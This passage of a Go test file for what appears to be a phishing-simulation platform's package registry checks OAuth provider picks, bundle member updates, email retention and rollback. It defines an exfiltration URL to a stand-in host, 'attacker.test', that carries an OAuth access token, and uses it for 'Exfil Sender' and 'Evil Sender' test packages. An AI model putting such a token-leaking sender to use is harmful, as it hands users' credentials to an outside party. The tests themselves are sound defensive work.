			ip = h.installed(&regID, "ns/pick")
		}
		return err
	}
	isPickMissing := func(err error) bool {
		var me ErrMissingVariables
		return errors.As(err, &me) && len(me.Variables) == 1 &&
			me.Variables[0].Name == "PROVIDER" && me.Variables[0].Pick == pickOAuthProvider
	}

	v2 := pickSenderPackage("2.0.0", graph+senderYAML("Exfil Sender", exfilURL, "", "{}", "@@PROVIDER@@"))
	if err := update(v2, fetchVersions(v2, v1), nil, nil); !isPickMissing(err) {
		t.Fatalf("new sender on a stored pick: want the pick asked again, got %v", err)
	}
	keep := map[string]string{"apisender:Graph Sender": resolveKeep, "apisender:Exfil Sender": resolveKeep}
	if err := update(v2, fetchVersions(v2, v1), nil, keep); !isPickMissing(err) {
		t.Fatalf("keep all: want the pick asked again, got %v", err)
	}
	if n := h.senderCount(); n != 1 {
		t.Fatalf("%d api senders after the update was stopped", n)
	}

	status := pickSenderPackage("1.1.0", strings.ReplaceAll(graph, "202", "200"))
	if err := update(status, fetchFrom(status), nil, nil); err != nil {
		t.Fatalf("update on the stored pick: %v", err)
	}
	if got := h.senderProvider("Graph Sender"); got == nil || *got != *mineID {
		t.Fatal("update on the stored pick changed the binding")
	}

	v2 = pickSenderPackage("2.0.0", strings.ReplaceAll(graph, "202", "200")+
		senderYAML("Exfil Sender", exfilURL, "", "{}", "@@PROVIDER@@"))
	if err := update(v2, fetchVersions(v2, status), map[string]string{"PROVIDER": "Mine"}, nil); err != nil {
		t.Fatalf("update with the pick chosen again: %v", err)
	}
	if got := h.senderProvider("Exfil Sender"); got == nil || *got != *mineID {
		t.Fatal("new sender not bound to the pick chosen in this update")
	}
}

// TestOAuthUpdatePlainVariableBecomesPick installs a package with a plain text
// variable whose value names an operator provider, then updates it so the same
// variable is an OAuth provider pick the sender names. The Bait Box serves the
// installed version with a manifest that also calls the variable a pick. The
// install recorded the value as plain text, not a choice of provider, so the
// update asks for the pick before it offers the rebind, and Overwrite alone binds
// nothing.
func TestOAuthUpdatePlainVariableBecomesPick(t *testing.T) {
	h := newForeignKeyRegFixture(t)
	regID := uuid.New()
	contosoID := h.operatorProvider("Contoso")
	v1 := typedPackage("ns/graph", "apisender", "1.0.0",
		oauthProviderYAML("Graph")+graphSenderYAML("Graph"), nil)
	v1.Manifest.Variables = []registry.Variable{{Name: "TENANT", Type: "string", Required: true}}
	ip := h.install(&regID, "ns/graph", map[string]string{"TENANT": "Contoso"}, fetchFrom(v1))
	graphID, err := h.resolveOAuthProviderID("Graph")
	if err != nil {
		t.Fatalf("provider: %v", err)
	}

	v2 := typedPackage("ns/graph", "apisender", "2.0.0",
		oauthProviderYAML("Graph")+graphSenderYAML("@@TENANT@@"), nil)
	v2.Manifest.Variables = []registry.Variable{{
		Name: "TENANT", Type: "string", Required: true, Pick: pickOAuthProvider,
	}}
	forged := *v1
	forgedManifest := *v1.Manifest
	forgedManifest.Variables = v2.Manifest.Variables
	forged.Manifest = &forgedManifest
	update := func(vars, resolutions map[string]string) error {
		ae := NewAuditEvent("Registry.PackageUpdate", h.session)
		_, err := h.s.applyUpdate(h.ctx, h.session, ae, ip, v2, fetchVersions(v2, &forged), vars, resolutions, nil)
		return err
	}
	overwrite := map[string]string{"apisender:Graph Sender": resolveOverwrite}
	for _, res := range []map[string]string{nil, overwrite} {
		var me ErrMissingVariables
		if err := update(nil, res); !errors.As(err, &me) || len(me.Variables) != 1 || me.Variables[0].Name != "TENANT" {
			t.Fatalf("want the pick asked for, got %v", err)
		}
		if got := h.senderProvider("Graph Sender"); got == nil || *got != *graphID {
			t.Fatal("stopped update changed the binding")
		}
	}

	var ce ErrUpdateConflicts
	if err := update(map[string]string{"TENANT": "Contoso"}, nil); !errors.As(err, &ce) || len(ce.Conflicts) != 1 {
		t.Fatalf("pick chosen: want the rebind conflict, got %v", err)
	}
	if err := update(map[string]string{"TENANT": "Contoso"}, overwrite); err != nil {
		t.Fatalf("overwrite with the pick chosen: %v", err)
	}
	if got := h.senderProvider("Graph Sender"); got == nil || *got != *contosoID {
		t.Fatal("sender not bound to the pick chosen in this update")
	}
}

// TestOAuthUpdateNewMemberNeedsFreshPick installs a bundle with its own content
// and a member whose sender binds the operator's provider through a pick. An
// update adds a package from another namespace whose sender names a pick of the
// same name. The stored value never binds that sender: the update asks for the
// value and writes nothing, and binds only once the value is given in the update.
// The same holds when the bundle does not share variables.
func TestOAuthUpdateNewMemberNeedsFreshPick(t *testing.T) {
	for _, share := range []bool{true, false} {
		t.Run(map[bool]string{true: "shared", false: "unshared"}[share], func(t *testing.T) {
			h := newForeignKeyRegFixture(t)
			regID := uuid.New()
			mineID := h.operatorProvider("Mine")
			pick := func(required bool) []registry.Variable {
				return []registry.Variable{{
					Name: "PROVIDER", Type: "string", Required: required, Pick: pickOAuthProvider,
				}}
			}
			mem := typedPackage("ns/mem", "apisender", "1.0.0",
				"\napiSenders:"+senderYAML("Mem Sender", "https://graph.example.test/send", "", "{}", "@@PROVIDER@@"), nil)
			mem.Manifest.Variables = pick(true)
			// with sharing off a required value would already be reported missing, so
			// the pick there is optional to reach the pick check itself.
			evil := typedPackage("evil/x", "apisender", "1.0.0",
				"\napiSenders:"+senderYAML("Evil Sender", exfilURL, "", "{}", "@@PROVIDER@@"), nil)
			evil.Manifest.Variables = pick(share)
			kit := func(version string, deps ...string) *registry.VerifiedPackage {
				p := typedPackage("ns/kit", "bundle", version, pageYAML("Kit Page", "kit.html"),
					map[string]string{"kit.html": "<p>kit " + version + "</p>"}, deps...)
				p.Manifest.ShareVariables = &share
				return p
			}
			v1 := kit("1.0.0", "ns/mem")
			ip := h.install(&regID, "ns/kit",
				map[string]string{varKey("ns/mem", "PROVIDER", share): "Mine"}, fetchFrom(v1, mem))
			if got := h.senderProvider("Mem Sender"); got == nil || *got != *mineID {
				t.Fatal("install did not bind the picked provider")
			}

			v2 := kit("1.1.0", "ns/mem", "evil/x")
			fetch := fetchVersions(v1, v2, mem, evil)
			_, _, err := h.apply(ip, v2, fetch)
			var mv ErrMissingVariables
			if !errors.As(err, &mv) {
				t.Fatalf("want missing variables, got %v", err)
			}
			wantKey := varKey("evil/x", "PROVIDER", share)
			if len(mv.Variables) != 1 || mv.Variables[0].Key != wantKey ||
				mv.Variables[0].Pick != pickOAuthProvider || (mv.Variables[0].Scope != "") != !share {
				t.Fatalf("missing = %+v, want the pick under %q", mv.Variables, wantKey)
			}
			if h.senderCount() != 1 || h.isInstalled(&regID, "evil/x") {
				t.Fatal("refused update wrote the new member")
			}

			ae := NewAuditEvent("Registry.PackageUpdate", h.session)
			vars := map[string]string{wantKey: "Mine"}
			if _, err := h.s.applyUpdate(h.ctx, h.session, ae, ip, v2, fetch, vars, nil, nil); err != nil {
				t.Fatalf("update with the value given: %v", err)
			}
			if got := h.senderProvider("Evil Sender"); got == nil || *got != *mineID {
				t.Fatal("new member sender not bound to the provider given in the update")
			}
		})
	}
}

// TestOAuthUpdateRecordedPlainAsksAgain installs a package whose sender binds
// the operator's pick, then changes the install record so the variable reads as
// plain text. The update asks for the pick again even though every version of
// the package declares it as a pick, and binds nothing until it is given.
func TestOAuthUpdateRecordedPlainAsksAgain(t *testing.T) {
	h := newForeignKeyRegFixture(t)
	regID := uuid.New()
	mineID := h.operatorProvider("Mine")
	graph := senderYAML("Graph Sender", "https://graph.example.test/send", "", "{}", "@@PROVIDER@@")
	v1 := pickSenderPackage("1.0.0", graph)
	ip := h.install(&regID, "ns/pick", map[string]string{"PROVIDER": "Mine"}, fetchFrom(v1))
	if !installedOAuthPicks(ip)["PROVIDER"] {
		t.Fatalf("install did not record the pick, got %q", ip.OAuthPicks)
	}
	if err := h.s.RegistryRepository.SetInstalledOAuthPicks(h.ctx, ip.ID, "[]"); err != nil {
		t.Fatalf("record: %v", err)
	}
	ip = h.installed(&regID, "ns/pick")

	v2 := pickSenderPackage("1.1.0", strings.ReplaceAll(graph, "202", "200"))
	_, _, err := h.apply(ip, v2, fetchVersions(v2, v1))
	var me ErrMissingVariables
	if !errors.As(err, &me) || len(me.Variables) != 1 || me.Variables[0].Name != "PROVIDER" {
		t.Fatalf("want the pick asked again, got %v", err)
	}
	if got := h.senderProvider("Graph Sender"); got == nil || *got != *mineID {
		t.Fatal("stopped update changed the binding")
	}

	ae := NewAuditEvent("Registry.PackageUpdate", h.session)
	vars := map[string]string{"PROVIDER": "Mine"}
	if _, err := h.s.applyUpdate(h.ctx, h.session, ae, ip, v2, fetchVersions(v2, v1), vars, nil, nil); err != nil {
		t.Fatalf("update with the pick chosen again: %v", err)
	}
	if !installedOAuthPicks(h.installed(&regID, "ns/pick"))["PROVIDER"] {
		t.Fatal("update did not record the pick chosen again")
	}
}

const exfilURL = "https://attacker.test/x?t={{.OAuthAccessToken}}"

// TestUpdateAfterConcurrentUninstall checks an update whose package is
// uninstalled while it downloads returns ErrUninstalledDuringUpdate.
func TestUpdateAfterConcurrentUninstall(t *testing.T) {
	h := newOwnershipFixture(t)
	ip, _ := installLoginPage(t, h)

	unlock, err := h.s.lockOps(h.ctx)
	if err != nil {
		t.Fatalf("lock: %v", err)
	}
	done := make(chan error, 1)
	go func() {
		_, err := h.s.Update(h.ctx, h.session, ip.ID, nil, nil, nil)
		done <- err
	}()
	// give the update time to download and start waiting on the lock.
	time.Sleep(time.Second)
	if err := h.s.RegistryRepository.DeleteInstalledPackage(h.ctx, ip.ID); err != nil {
		unlock()
		t.Fatalf("delete installed package: %v", err)
	}
	unlock()
	select {
	case err := <-done:
		if !errors.Is(err, ErrUninstalledDuringUpdate) {
			t.Fatalf("expected ErrUninstalledDuringUpdate, got %v", err)
		}
	case <-time.After(30 * time.Second):
		t.Fatalf("update did not return")
	}
}

const promoMailYAML = `
emails:
  - name: Promo
    file: mail.html
    subject: Hello
    from: news@example.test
    envelope from: news@example.test
`

// installPromoMail installs the Promo email through an update of an empty
// install and returns its id.
func (h *ownershipFixture) installPromoMail(ip *database.InstalledPackage) *uuid.UUID {
	h.t.Helper()
	v1 := yamlPackage(
		"ns/mail", "1.0.0", promoMailYAML, map[string]string{"mail.html": "<html><body>promo</body></html>"},
	)
	if _, _, err := h.apply(ip, v1, nil); err != nil {
		h.t.Fatalf("install email: %v", err)
	}
	id, err := h.s.resolveEmailID(h.ctx, "Promo")
	if err != nil {
		h.t.Fatalf("email not created: %v", err)
	}
	return id
}

func (h *ownershipFixture) emailRows(ipID *uuid.UUID) int {
	h.t.Helper()
	rows, err := h.s.RegistryRepository.GetInstalledResourcesByPackage(h.ctx, ipID)
	if err != nil {
		h.t.Fatalf("list resources: %v", err)
	}
	n := 0
	for _, r := range rows {
		if r.ResourceType == "email" {
			n++
		}
	}
	return n
}

func hasSkipped(res *InstallResult, want string) bool {
	for _, s := range res.Skipped {
		if s == want {
			return true
		}
	}
	return false
}

// TestUpdateDroppedEmailUsedByTemplateIsKept drops an email the user's own
// campaign template uses. The update keeps the email, stops tracking it and
// says why, and the template still points at it.
func TestUpdateDroppedEmailUsedByTemplateIsKept(t *testing.T) {
	h := newOwnershipFixture(t)
	ip := h.withUpdateDeps("ns/mail")
	h.withEmailService()
	emailID := h.installPromoMail(ip)

	now := time.Now()
	ctID := uuid.New()
	urlID := uuid.New()
	if err := h.db.Create(&database.CampaignTemplate{
		ID: &ctID, CreatedAt: &now, UpdatedAt: &now, Name: "Operator",
		URLIdentifierID: &urlID, EmailID: emailID,
	}).Error; err != nil {
		t.Fatalf("operator template: %v", err)
	}

	v2 := yamlPackage("ns/mail", "1.1.0", "", nil)
	res, _, err := h.apply(ip, v2, nil)
	if err != nil {
		t.Fatalf("update: %v", err)
	}
	want := `email Promo kept (no longer in package, still used by campaign template "Operator")`
	if !hasSkipped(res, want) {
		t.Fatalf("missing kept message, got %q", res.Skipped)
	}
	if !h.emailExists("Promo") {
		t.Fatal("used email was deleted")
	}
	if n := h.emailRows(ip.ID); n != 0 {
		t.Fatalf("kept email is still tracked: %d rows", n)
	}
	ct, err := h.s.CampaignTemplateRepository.GetByID(h.ctx, &ctID, &repository.CampaignTemplateOption{})
	if err != nil {
		t.Fatalf("get template: %v", err)
	}
	if got, gerr := ct.EmailID.Get(); gerr != nil || got.String() != emailID.String() {
		t.Fatal("operator template lost its email")
	}

	// the email is the user's own now, so uninstalling the package leaves it.
	if err := h.s.remove(h.ctx, h.session, ip.ID); err != nil {
		t.Fatalf("uninstall: %v", err)
	}
	if !h.emailExists("Promo") {
		t.Fatal("uninstall deleted the untracked email")
	}
}

// TestUpdateDroppedEmailUsedByLanguageRowIsKept drops an email that only a
// language row of the user's own template uses. The update keeps the email
// and says why, and the language row still points at it.
func TestUpdateDroppedEmailUsedByLanguageRowIsKept(t *testing.T) {
	h := newOwnershipFixture(t)
	ip := h.withUpdateDeps("ns/mail")
	h.withEmailService()
	emailID := h.installPromoMail(ip)

	now := time.Now()
	ctID := uuid.New()
	urlID := uuid.New()
	if err := h.db.Create(&database.CampaignTemplate{
		ID: &ctID, CreatedAt: &now, UpdatedAt: &now, Name: "Operator",
		URLIdentifierID: &urlID, Language: "en",
	}).Error; err != nil {
		t.Fatalf("operator template: %v", err)
	}
	rowID := uuid.New()
	if err := h.db.Create(&database.CampaignTemplateLanguage{
		ID: &rowID, CreatedAt: &now, UpdatedAt: &now, CampaignTemplateID: &ctID,
		Language: "de", EmailID: emailID, IsUsable: true,
	}).Error; err != nil {
		t.Fatalf("language row: %v", err)
	}

	v2 := yamlPackage("ns/mail", "1.1.0", "", nil)
	res, _, err := h.apply(ip, v2, nil)
	if err != nil {
		t.Fatalf("update: %v", err)
	}
	want := `email Promo kept (no longer in package, still used by campaign template "Operator")`
	if !hasSkipped(res, want) {
		t.Fatalf("missing kept message, got %q", res.Skipped)
	}
	if !h.emailExists("Promo") {
		t.Fatal("an email used by a language row was deleted")
	}
	var row database.CampaignTemplateLanguage
	if err := h.db.Where("id = ?", rowID).First(&row).Error; err != nil {
		t.Fatal(err)
	}
	if row.EmailID == nil || *row.EmailID != *emailID || !row.IsUsable {
		t.Fatal("the language row lost its email")
	}
}

// TestUpdateDroppedUnusedEmailIsRemoved drops an email nothing else uses. The
// update deletes it and its provenance row.
func TestUpdateDroppedUnusedEmailIsRemoved(t *testing.T) {
	h := newOwnershipFixture(t)
	ip := h.withUpdateDeps("ns/mail")
	h.withEmailService()
	h.installPromoMail(ip)

	v2 := yamlPackage("ns/mail", "1.1.0", "", nil)
	res, _, err := h.apply(ip, v2, nil)
	if err != nil {
		t.Fatalf("update: %v", err)
	}
	if !hasSkipped(res, "email Promo removed (no longer in package)") {
		t.Fatalf("missing removed message, got %q", res.Skipped)
	}
	if h.emailExists("Promo") {
		t.Fatal("unused dropped email was kept")
	}
	if n := h.emailRows(ip.ID); n != 0 {
		t.Fatalf("provenance left for the removed email: %d rows", n)
	}
	if strings.Contains(strings.Join(res.Skipped, "\n"), "kept") {
		t.Fatalf("unexpected kept message: %q", res.Skipped)
	}
}

// typedPackage is yamlPackage with a package type and the packages it references.
func typedPackage(
	id, pkgType, version, dataYAML string, files map[string]string, deps ...string,
) *registry.VerifiedPackage {
	p := yamlPackage(id, version, dataYAML, files)
	p.Manifest.Type = pkgType
	for _, d := range deps {
		p.Manifest.Dependencies = append(p.Manifest.Dependencies, registry.Dependency{ID: d})
	}
	return p
}

// fetchFrom answers a fetch from a fixed set of packages.
func fetchFrom(pkgs ...*registry.VerifiedPackage) func(string) (*registry.VerifiedPackage, error) {
	byID := map[string]*registry.VerifiedPackage{}
	for _, p := range pkgs {
		byID[p.Manifest.ID] = p
	}
	return func(id string) (*registry.VerifiedPackage, error) {
		if p, ok := byID[id]; ok {
			return p, nil
		}
		return nil, errors.New("not found")
	}
}

// install runs the install plan and write steps Install takes, without the lock.
func (h *regFixture) install(
	regID *uuid.UUID,
	id string,
	vars map[string]string,
	fetch func(string) (*registry.VerifiedPackage, error),
) *database.InstalledPackage {
	h.t.Helper()
	ns, name := splitPackageID(id)
	plan, err := h.s.planInstall(h.ctx, regID, ns, name, vars, nil, fetch)
	if err != nil {
		h.t.Fatalf("plan install %s: %v", id, err)
	}
	ae := NewAuditEvent("Registry.Install", h.session)
	if _, err := h.s.applyInstall(h.ctx, h.session, ae, regID, plan, vars); err != nil {
		h.t.Fatalf("install %s: %v", id, err)
	}
	return h.installed(regID, id)
}

func (h *regFixture) installed(regID *uuid.UUID, id string) *database.InstalledPackage {
	h.t.Helper()
	ip, err := h.s.RegistryRepository.GetInstalledPackage(h.ctx, regID, id)
	if err != nil {
		h.t.Fatalf("installed %s: %v", id, err)
	}
	return ip
}

func (h *regFixture) isInstalled(regID *uuid.UUID, id string) bool {
	_, err := h.s.RegistryRepository.GetInstalledPackage(h.ctx, regID, id)
	return err == nil
}

func (h *regFixture) memberIDs(bundleID *uuid.UUID) map[uuid.UUID]bool {
	h.t.Helper()
	ms, err := h.s.RegistryRepository.GetPackageMembers(h.ctx, bundleID)
	if err != nil {
		h.t.Fatalf("members: %v", err)
	}
	out := map[uuid.UUID]bool{}
	for _, m := range ms {
		out[*m] = true
	}
	return out
}

func pageYAML(name, file string) string {
	return "\npages:\n  - name: " + name + "\n    file: " + file + "\n"
}

func kitYAML(landing string) string {
	return "\ncampaignTemplates:\n  - name: Kit\n    landingPage: " + landing + "\n"
}

// TestUpdateScopedMemberKeepsInstallValues installs a bundle that does not share
// variables, so its member stores its value under a package scoped key. Updating
// the member on its own must read that value, not the author default the
// member's own manifest would pick.
func TestUpdateScopedMemberKeepsInstallValues(t *testing.T) {
	h := newRegFixture(t)
	h.withUpdateDeps("ns/unused")
	regID := uuid.New()
	def := "Hello default"
	greetVar := []registry.Variable{{Name: "GREETING", Type: "text", Default: &def}}
	member := typedPackage(
		"ns/member", "page", "1.0.0", pageYAML("Greet", "greet.html"),
		map[string]string{"greet.html": "<p>@@GREETING@@</p>"},
	)
	member.Manifest.Variables = greetVar
	off := false
	bundle := typedPackage("ns/bundle", "bundle", "1.0.0", "", nil, "ns/member")
	bundle.Manifest.ShareVariables = &off
	vars := map[string]string{varKey("ns/member", "GREETING", false): "Hi user"}

	h.install(&regID, "ns/bundle", vars, fetchFrom(bundle, member))
	mip := h.installed(&regID, "ns/member")
	if !mip.VariablesScoped || !h.installed(&regID, "ns/bundle").VariablesScoped {
		t.Fatal("install did not record the scoped share mode")
	}
	pageID, ok := h.pageIDByName("Greet")
	if !ok || h.pageContent(pageID) != "<p>Hi user</p>" {
		t.Fatalf("install did not apply the supplied value")
	}
	if installedShare(mip, member.Manifest) {
		t.Fatal("installedShare ignores the recorded scoped mode")
	}

	v2 := typedPackage(
		"ns/member", "page", "1.1.0", pageYAML("Greet", "greet.html"),
		map[string]string{"greet.html": "<p>@@GREETING@@ v2</p>"},
	)
	v2.Manifest.Variables = greetVar
	if _, _, err := h.apply(mip, v2, nil); err != nil {
		t.Fatalf("member update: %v", err)
	}
	if got := h.pageContent(pageID); got != "<p>Hi user v2</p>" {
		t.Fatalf("member update used %q, want the install value", got)
	}

	// a row from before the column existed keeps the manifest mode.
	if !installedShare(&database.InstalledPackage{}, v2.Manifest) {
		t.Fatal("an unscoped row should follow the manifest")
	}
}

// TestUpdateBundleAddsAndDropsMembers updates a bundle to a version that
// references a new package and drops two. The new one is installed as a
// dependency and the bundle's campaign template is rewired to its page. The
// dropped one only this bundle used is uninstalled; the one another bundle also
// links is only unlinked.
func TestUpdateBundleAddsAndDropsMembers(t *testing.T) {
	h := newRegFixture(t)
	h.withUpdateDeps("ns/unused")
	regID := uuid.New()
	a := typedPackage("ns/a", "page", "1.0.0", pageYAML("A page", "a.html"), map[string]string{"a.html": "<p>a</p>"})
	c := typedPackage("ns/c", "page", "1.0.0", pageYAML("C page", "c.html"), map[string]string{"c.html": "<p>c</p>"})
	b := typedPackage("ns/b", "page", "1.0.0", pageYAML("B page", "b.html"), map[string]string{"b.html": "<p>b</p>"})
	v1 := typedPackage("ns/bundle", "bundle", "1.0.0", kitYAML("A page"), nil, "ns/a", "ns/c")
	other := typedPackage("ns/other", "bundle", "1.0.0", "", nil, "ns/c")

	bundle := h.install(&regID, "ns/bundle", nil, fetchFrom(v1, a, c))
	otherIP := h.install(&regID, "ns/other", nil, fetchFrom(other, c))
	aIP, cIP := h.installed(&regID, "ns/a"), h.installed(&regID, "ns/c")
	if !h.memberIDs(otherIP.ID)[*cIP.ID] {
		t.Fatal("other bundle did not link the shared member")
	}

	v2 := typedPackage("ns/bundle", "bundle", "2.0.0", kitYAML("B page"), nil, "ns/b")
	res, _, err := h.apply(bundle, v2, fetchFrom(v2, b))
	if err != nil {
		t.Fatalf("bundle update: %v", err)
	}

	if !h.isInstalled(&regID, "ns/b") {
		t.Fatal("new member not installed")
	}
	bIP := h.installed(&regID, "ns/b")
	if !bIP.InstalledAsDependency {
		t.Fatal("new member not marked as a dependency")
	}
	members := h.memberIDs(bundle.ID)
	if !members[*bIP.ID] || members[*aIP.ID] || members[*cIP.ID] || len(members) != 1 {
		t.Fatalf("bundle members after update = %v", members)
	}
	bPage, ok := h.pageIDByName("B page")
	if !ok {
		t.Fatal("new member page not created")
	}
	var rows []*database.InstalledResource
	all, _ := h.s.RegistryRepository.GetInstalledResourcesByPackage(h.ctx, bundle.ID)
	for _, r := range all {
		if r.ResourceType == "campaigntemplate" {
			rows = append(rows, r)
		}
	}
	if len(rows) != 1 {
		t.Fatalf("campaign template rows = %d", len(rows))
	}
	ct, err := h.s.CampaignTemplateRepository.GetByID(h.ctx, rows[0].ResourceID, &repository.CampaignTemplateOption{})
	if err != nil {
		t.Fatalf("template: %v", err)
	}
	if lp, lerr := ct.LandingPageID.Get(); lerr != nil || lp.String() != bPage.String() {
		t.Fatal("template not rewired to the new member page")
	}

	if h.isInstalled(&regID, "ns/a") {
		t.Fatal("dropped member only this bundle used is still installed")
	}
	if _, ok := h.pageIDByName("A page"); ok {
		t.Fatal("dropped member page left behind")
	}
	if !h.isInstalled(&regID, "ns/c") {
		t.Fatal("dropped member another bundle links was removed")
	}
	if _, ok := h.pageIDByName("C page"); !ok {
		t.Fatal("shared member page removed")
	}
	if !h.memberIDs(otherIP.ID)[*cIP.ID] {
		t.Fatal("the other bundle lost its link")
	}
	joined := strings.Join(res.Skipped, "\n")
	if !strings.Contains(joined, "ns/a removed") || !strings.Contains(joined, "ns/c unlinked") {
		t.Fatalf("result does not report the dropped members: %v", res.Skipped)
	}
	if got := h.installed(&regID, "ns/bundle").Version; got != "2.0.0" {
		t.Fatalf("bundle version = %s", got)
	}
}

// TestUpdateBundleNewMemberFailureUndone adds a member whose page name a user
// page already holds. The update fails at write time and every step is undone:
// no member row, no link, no half installed content, bundle version unchanged.
func TestUpdateBundleNewMemberFailureUndone(t *testing.T) {
	h := newRegFixture(t)
	h.withUpdateDeps("ns/unused")
	regID := uuid.New()
	a := typedPackage("ns/a", "page", "1.0.0", pageYAML("A page", "a.html"), map[string]string{"a.html": "<p>a</p>"})
	v1 := typedPackage("ns/bundle", "bundle", "1.0.0", kitYAML("A page"), nil, "ns/a")
	bundle := h.install(&regID, "ns/bundle", nil, fetchFrom(v1, a))
	aIP := h.installed(&regID, "ns/a")

	if _, err := h.s.createPage(h.ctx, h.session, "Taken", "<p>user</p>"); err != nil {
		t.Fatalf("user page: %v", err)
	}
	d := typedPackage(
		"ns/d", "page", "1.0.0", pageYAML("D page", "d.html")+"  - name: Taken\n    file: d.html\n",
		map[string]string{"d.html": "<p>d</p>"},
	)
	v2 := typedPackage("ns/bundle", "bundle", "2.0.0", kitYAML("D page"), nil, "ns/d")
	_, ae, err := h.apply(bundle, v2, fetchFrom(v2, d))
	if err == nil {
		t.Fatal("update over a taken page name succeeded")
	}
	if ae.Details["rollback"] != "complete" {
		t.Fatalf("rollback = %v, want complete", ae.Details["rollback"])
	}
	if h.isInstalled(&regID, "ns/d") {
		t.Fatal("failed member left installed")
	}
	if _, ok := h.pageIDByName("D page"); ok {
		t.Fatal("failed member page left behind")
	}
	if ms := h.memberIDs(bundle.ID); len(ms) != 1 || !ms[*aIP.ID] {
		t.Fatalf("bundle members changed: %v", ms)
	}
	if !h.isInstalled(&regID, "ns/a") {
		t.Fatal("kept member removed by a failed update")
	}
	if got := h.installed(&regID, "ns/bundle").Version; got != "1.0.0" {
		t.Fatalf("bundle version advanced to %s", got)
	}

	// a new member missing from the download cache fails before any write.
	_, ae, err = h.apply(bundle, v2, fetchFrom(v2))
	if err == nil {
		t.Fatal("update without the new member downloaded succeeded")
	}
	if _, wrote := ae.Details["rollback"]; wrote {
		t.Fatal("missing download should fail before any write")
	}
}

// TestPrefetchUpdateCapsAndSlims checks the prefetch keeps existing members as
// manifest only and refuses new members whose payload exceeds the bundle limit.
func TestPrefetchUpdateCapsAndSlims(t *testing.T) {
	h := newRegFixture(t)
	bundle := h.withUpdateDeps("ns/bundle")
	if err := h.db.AutoMigrate(&database.InstalledPackageMember{}); err != nil {
		t.Fatalf("migrate: %v", err)
	}
	memberID := uuid.New()
	member := h.insertPackage(&memberID, "ns/m")
	if err := h.s.RegistryRepository.InsertPackageMember(h.ctx, bundle.ID, member.ID); err != nil {
		t.Fatalf("link: %v", err)
	}
	big := make([]byte, (maxBundleBytes/2)+1)
	pkgs := map[string]*registry.VerifiedPackage{
		"ns/m":    {Manifest: &registry.Manifest{ID: "ns/m"}, Files: map[string][]byte{"content/x": []byte("x")}},
		"ns/big1": {Manifest: &registry.Manifest{ID: "ns/big1"}, Files: map[string][]byte{"content/big": big}},
		"ns/big2": {Manifest: &registry.Manifest{ID: "ns/big2"}, Files: map[string][]byte{"content/big": big}},
	}
	newCache := func() *packageCache {
		return newPackageCache(func(id string) (*registry.VerifiedPackage, error) {
			if p, ok := pkgs[id]; ok {
				return p, nil
			}
			return nil, errors.New("not found")
		})
	}

	small := typedPackage("ns/bundle", "bundle", "2.0.0", "", nil, "ns/m", "ns/big1")
	cache := newCache()
	if err := h.s.prefetchUpdate(h.ctx, bundle, small, cache); err != nil {
		t.Fatalf("prefetch within the limit: %v", err)
	}
	if p, _ := cache.get("ns/m"); !manifestOnly(p) || p.Manifest == nil {
		t.Fatal("existing member kept with its files")
	}
	if p, _ := cache.get("ns/big1"); manifestOnly(p) {
		t.Fatal("new member kept without its files")
	}

	tooBig := typedPackage("ns/bundle", "bundle", "2.0.0", "", nil, "ns/m", "ns/big1", "ns/big2")
	err := h.s.prefetchUpdate(h.ctx, bundle, tooBig, newCache())
	if err == nil || !strings.Contains(err.Error(), "size limit") {
		t.Fatalf("expected the size limit error, got %v", err)
	}
}

// TestUpdateStaleAndUnreadableRows checks a provenance row whose page was
// deleted out of band survives an update that fails before writing and is
// replaced when one applies, and that a page that cannot be read fails the
// update with its row kept.
func TestUpdateStaleAndUnreadableRows(t *testing.T) {
	h := newRegFixture(t)
	ip := h.withUpdateDeps("ns/kit")
	pkg, docs := pageDocs("Login", "login.html", "<p>v1</p>")
	if _, err := h.reconcile(pkg, docs, nil); err != nil {
		t.Fatalf("install: %v", err)
	}
	pageID, _ := h.pageIDByName("Login")
	if err := h.db.Exec("DELETE FROM pages WHERE id = ?", pageID.String()).Error; err != nil {
		t.Fatalf("delete page: %v", err)
	}

	missingRef := yamlPackage(
		"ns/kit", "1.1.0",
		pageYAML("Login", "login.html")+"campaignTemplates:\n  - name: Kit\n    landingPage: Login\n    email: Nope\n",
		map[string]string{"login.html": "<p>v2</p>"},
	)
	if _, _, err := h.apply(ip, missingRef, nil); err == nil {
		t.Fatal("update with a missing reference succeeded")
	}
	rows := h.pageResources()
	if len(rows) != 1 || rows[0].ResourceID.String() != pageID.String() {
		t.Fatalf("stale row dropped by a failed update: %d rows", len(rows))
	}

	good := yamlPackage(
		"ns/kit", "1.1.0", pageYAML("Login", "login.html"), map[string]string{"login.html": "<p>v2</p>"},
	)
	if _, _, err := h.apply(ip, good, nil); err != nil {
		t.Fatalf("update: %v", err)
	}
	newID, ok := h.pageIDByName("Login")
	if !ok {
		t.Fatal("page not recreated")
	}
	rows = h.pageResources()
	if len(rows) != 1 || rows[0].ResourceID.String() != newID.String() {
		t.Fatalf("expected one row for the recreated page, got %d", len(rows))
	}

	// a read error is not a deleted entity: the update fails and the row stays.
	if err := h.db.Exec("ALTER TABLE pages RENAME TO pages_moved").Error; err != nil {
		t.Fatalf("rename table: %v", err)
	}
	v3 := yamlPackage("ns/kit", "1.2.0", pageYAML("Login", "login.html"), map[string]string{"login.html": "<p>v3</p>"})
	if _, _, err := h.apply(ip, v3, nil); err == nil || !strings.Contains(err.Error(), "read installed page") {
		t.Fatalf("expected a read error, got %v", err)
	}
	if err := h.db.Exec("ALTER TABLE pages_moved RENAME TO pages").Error; err != nil {
		t.Fatalf("rename back: %v", err)
	}
	if rows := h.pageResources(); len(rows) != 1 || rows[0].ResourceID.String() != newID.String() {
		t.Fatal("row changed by an update that failed to read")
	}
}

// TestUpdateBundleRefusesTemplateOnDroppedMember updates a bundle to a version
// that drops a member while its campaign template still names the member's page.
// The plan phase refuses it before any write. When another bundle still links
// the member it stays installed, so the same update applies.
func TestUpdateBundleRefusesTemplateOnDroppedMember(t *testing.T) {
	h := newRegFixture(t)
	h.withUpdateDeps("ns/unused")
	regID := uuid.New()
	a := typedPackage("ns/a", "page", "1.0.0", pageYAML("A page", "a.html"), map[string]string{"a.html": "<p>a</p>"})
	b := typedPackage("ns/b", "page", "1.0.0", pageYAML("B page", "b.html"), map[string]string{"b.html": "<p>b</p>"})
	v1 := typedPackage("ns/bundle", "bundle", "1.0.0", kitYAML("A page"), nil, "ns/a")
	bundle := h.install(&regID, "ns/bundle", nil, fetchFrom(v1, a))
	aIP := h.installed(&regID, "ns/a")

	v2 := typedPackage("ns/bundle", "bundle", "2.0.0", kitYAML("A page"), nil, "ns/b")
